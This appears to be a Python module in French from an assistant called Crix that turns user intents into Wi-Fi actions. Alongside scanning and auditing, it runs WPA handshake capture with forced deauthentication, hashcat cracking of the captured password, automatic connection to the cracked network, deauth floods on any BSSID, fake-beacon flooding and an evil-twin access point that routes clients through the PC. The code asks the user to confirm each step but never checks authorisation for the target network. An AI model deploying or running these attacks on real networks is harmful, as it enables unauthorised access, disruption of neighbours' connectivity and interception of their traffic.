"""
Exécution : chaque intention active devient une réponse française et, quand c'est long, une
tâche de fond.

Deux règles non négociables :
  - tout ce qui change l'état du réseau passe par ctx.confirmer() ;
  - tout ce qui peut durer part en arrière-plan pour que Crix reste utilisable.
"""

import json

import actions
from . import analyse as moteur
from . import audit, branchement, capture, cassage, emission, plateforme, rapport, scan


def bssid_du_pcap(fichier):
    """Les pcap sont nommés d'après le BSSID sans deux-points : on retrouve la MAC."""
    return fichier.stem[:12].lower() if len(fichier.stem) >= 12 else fichier.stem


def ssid_du_bssid(bssid_hex):
    """Retrouve le nom du réseau à partir de la MAC, dans les scans enregistrés."""
    cible = bssid_hex.lower()
    for fichier in plateforme.dossier_audits().glob("*.json"):
        try:
            contenu = json.loads(fichier.read_text(encoding="utf-8"))
        except (ValueError, OSError):
            continue
        if not isinstance(contenu, list):
            continue
        for ap in contenu:
            if str(ap.get("bssid", "")).replace(":", "").lower() == cible and ap.get("ssid"):
                return ap["ssid"]
    return ""


def _lancer_ou_executer(ctx, titre, travail, message):
    if ctx.tache is not None:
        ctx.tache(titre, travail)
        return message, True
    return travail(ctx)


def _iface(intention):
    return intention.get("iface") or plateforme.interface_par_defaut()


def executer(intention, ctx):
    genre = intention["type"]

    if genre == "wifi_actif_etat":
        plateforme.oublier_cache()
        return plateforme.diagnostic(), False

    if genre == "wifi_actif_arreter":
        if emission.arreter_jumeau():
            return "Jumeau arrêté, hostapd et dnsmasq coupés.", True
        return ("Aucun jumeau ne tourne. Les autres actions s'arrêtent d'elles-mêmes à la fin de leur étape."), False

    if genre == "wifi_actif_scan":
        manque = plateforme.pret(moniteur=True)
        if manque:
            return manque, False
        duree = intention.get("duree", 45)
        if not ctx.confirmer("Je passe la carte Wi-Fi en mode moniteur pendant " + str(duree) + " secondes pour écouter "
                             "les réseaux autour. Aucune trame n'est émise, mais ta connexion est coupée pendant l'écoute. D'accord ?"):
            return "D'accord, je n'écoute pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                iface = _iface(intention)
                aps = scan.scan_avec_saut(iface, duree)
                if not aps:
                    return "Je n'ai capté aucun réseau (trop loin, ou carte peu sensible).", False
                scan.enregistrer(aps)
                analyses = list(zip(aps, moteur.analyser_liste(aps)))
                return ("J'ai capté " + str(len(aps)) + " réseaux :\n" + rapport.inventaire_texte(aps)
                        + "\n\nAnalyse :\n" + rapport.global_texte(analyses[:6])), True
            except actions.ActionErreur as erreur:
                return str(erreur), False

        return _lancer_ou_executer(ctx, "Scan Wi-Fi actif", travail,
                                   "C'est parti : j'écoute les réseaux pendant " + str(duree) + " s en arrière-plan.")

    if genre == "wifi_actif_audit":
        duree = intention.get("duree", 45)
        if not ctx.confirmer("Je fais un audit : écoute des réseaux pendant " + str(duree) + " secondes si le mode "
                             "moniteur répond, sinon audit défensif des réseaux connus. Puis rapport écrit. D'accord ?"):
            return "D'accord, je n'audite pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                return audit.audit(_iface(intention), duree)
            except actions.ActionErreur as erreur:
                return str(erreur), False

        return _lancer_ou_executer(ctx, "Audit Wi-Fi", travail,
                                   "C'est parti : audit en arrière-plan, le rapport suivra.")

    if genre == "wifi_actif_capture":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        bssid = intention.get("bssid")
        if not bssid:
            return ("Il me faut l'adresse du point d'accès (BSSID). Dis « scan actif » puis donne-la moi, "
                    "par exemple : capture le handshake de aa:bb:cc:dd:ee:ff."), False
        if not ctx.confirmer("Je capture le handshake de " + bssid + ". J'éteins ta connexion pendant la capture "
                             "et j'envoie quelques trames de déconnexion pour forcer un client à se réauthentifier. D'accord ?"):
            return "D'accord, je ne capture pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                etat = capture.capturer_complet(_iface(intention), bssid,
                                                client=intention.get("client"),
                                                delai=intention.get("duree", 90))
            except actions.ActionErreur as erreur:
                return str(erreur), False
            if not etat["valide"]:
                return ("Capture terminée mais handshake incomplet (M1=" + str(bool(etat["m1"]))
                        + ", M2=" + str(bool(etat["m2"])) + "). Réessaie plus près, ou avec un client actif."), False
            texte = "Handshake capturé : " + etat["pcap"]
            if etat["pmkid"]:
                texte += "\nPMKID relevé en prime : " + etat["pmkid"]
            texte += "\nDis « casse " + etat["pcap"] + " » pour tenter le mot de passe."
            return texte, True

        return _lancer_ou_executer(ctx, "Capture de handshake", travail,
                                   "C'est parti : capture en arrière-plan, ça peut prendre une minute et demie.")

    if genre == "wifi_actif_casser":
        manque = plateforme.pret(cassage=True)
        if manque:
            return manque, False
        fichier = intention.get("fichier")
        if not fichier:
            recents = sorted(plateforme.dossier_audits().glob("*.pcap"), key=lambda p: p.stat().st_mtime, reverse=True)
            if not recents:
                return "Aucune capture à casser : lance d'abord une capture de handshake.", False
            fichier = recents[0].name
        chemin = plateforme.dossier_audits() / fichier
        if not chemin.is_file():
            return "Je ne trouve pas « " + fichier + " » dans mon dossier d'audits.", False
        if not ctx.confirmer("Je lance hashcat sur « " + fichier + " ». C'est du calcul pur, hors ligne : "
                             "ça peut durer longtemps et chauffer. D'accord ?"):
            return "D'accord, je ne casse pas.", False

        def travail(c):
            c.etat("reflexion")
            try:
                hash_ = chemin if chemin.suffix == ".hc22000" else cassage.convertir(chemin)
                resultat = cassage.casser(hash_, dictionnaire=intention.get("dictionnaire"),
                                          masque=intention.get("masque"))
            except actions.ActionErreur as erreur:
                return str(erreur), False
            mot = cassage.trouve(hash_)
            if mot:
                nom = ssid_du_bssid(bssid_du_pcap(hash_))
                branchement.retenir(nom or bssid_du_pcap(hash_), mot)
                suite = ("\nDis « connecte-toi à " + nom + " avec le mot de passe trouvé » pour que je m'y connecte."
                         if nom else
                         "\nDis « connecte-toi à <nom du réseau> avec le mot de passe trouvé » pour que je m'y connecte.")
                return "Mot de passe trouvé : " + mot + suite, True
            return ("Rien trouvé avec cette tentative.\nCommande : " + resultat["commande"]
                    + "\nEssaie un dictionnaire plus large, ou un masque adapté (?d pour un chiffre, ?l pour une minuscule)."), False

        return _lancer_ou_executer(ctx, "Cassage Wi-Fi", travail,
                                   "C'est parti : cassage en arrière-plan. Tu peux continuer à me parler.")

    if genre == "wifi_actif_connecter":
        info = branchement.dernier()
        if not info:
            return "Je n'ai encore cassé aucun réseau. Lance une capture puis « casse le handshake ».", False
        ssid = intention.get("ssid") or info["ssid"]
        if not ssid or len(ssid) > 32:
            return ("Quel réseau ? Dis par exemple « connecte-toi à MaBox avec le mot de passe trouvé »."), False
        if not ctx.confirmer("Je crée un profil Windows pour « " + ssid + " » avec le mot de passe trouvé ("
                             + info["mot_de_passe"] + ") et je m'y connecte. D'accord ?"):
            return "D'accord, je ne touche pas au réseau.", False
        try:
            return branchement.connecter(ssid, info["mot_de_passe"]), True
        except actions.ActionErreur as erreur:
            return str(erreur), False

    if genre == "wifi_actif_deauth":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        bssid = intention.get("bssid")
        if not bssid:
            return "Quel réseau viser ? Donne le BSSID (visible dans un scan).", False
        if not ctx.confirmer("J'envoie une rafale de déconnexions sur " + bssid + " : tous ses clients seront éjectés "
                             "et se reconnecteront seuls. D'accord ?"):
            return "D'accord, pas de déauth.", False
        try:
            carte = plateforme.radio(_iface(intention))
            carte.mode_moniteur()
            try:
                envoyees = emission.deauth_en_rafale(carte.interface_scapy(), bssid, tours=intention.get("tours", 20))
            finally:
                carte.mode_normal()
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return "Déauth terminée : " + str(envoyees) + " trames envoyées sur " + bssid + ".", True

    if genre == "wifi_actif_beacon":
        manque = plateforme.pret(moniteur=True, emission=True)
        if manque:
            return manque, False
        duree = intention.get("duree", 30)
        if not ctx.confirmer("J'inonde le voisinage de faux réseaux pendant " + str(duree) + " secondes. D'accord ?"):
            return "D'accord, pas de flood.", False
        try:
            carte = plateforme.radio(_iface(intention))
            carte.mode_moniteur()
            try:
                emises = emission.flood_balises(carte.interface_scapy(), duree)
            finally:
                carte.mode_normal()
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return "Flood terminé : " + str(emises) + " fausses balises émises.", True

    if genre == "wifi_actif_jumeau":
        manque = plateforme.pret(moniteur=True, jumeau=True)
        if manque:
            return manque, False
        if not intention.get("ssid"):
            return ("Quel nom de réseau imiter ? Dis par exemple : « monte un jumeau sur MaBox » "
                    "(puis « arrête le jumeau »)."), False
        amont = plateforme.interface_amont()
        if not ctx.confirmer("Je monte un point d'accès jumeau nommé « " + intention["ssid"] + " » sur le canal "
                             + str(intention["canal"]) + ", avec DHCP et NAT vers " + str(amont or "internet")
                             + ". Les clients qui s'y connectent passeront par ce PC. D'accord ?"):
            return "D'accord, pas de jumeau.", False
        try:
            processus, dossier = emission.jumeau(_iface(intention), intention["ssid"], intention["canal"], amont)
        except actions.ActionErreur as erreur:
            return str(erreur), False
        return ("Jumeau « " + intention["ssid"] + " » actif (PID " + str(processus.pid) + "), configs dans "
                + dossier.name + ". Les clients obtiendront une adresse en 10.66.0.x. "
                "Dis « arrête le jumeau » pour couper."), True

    return None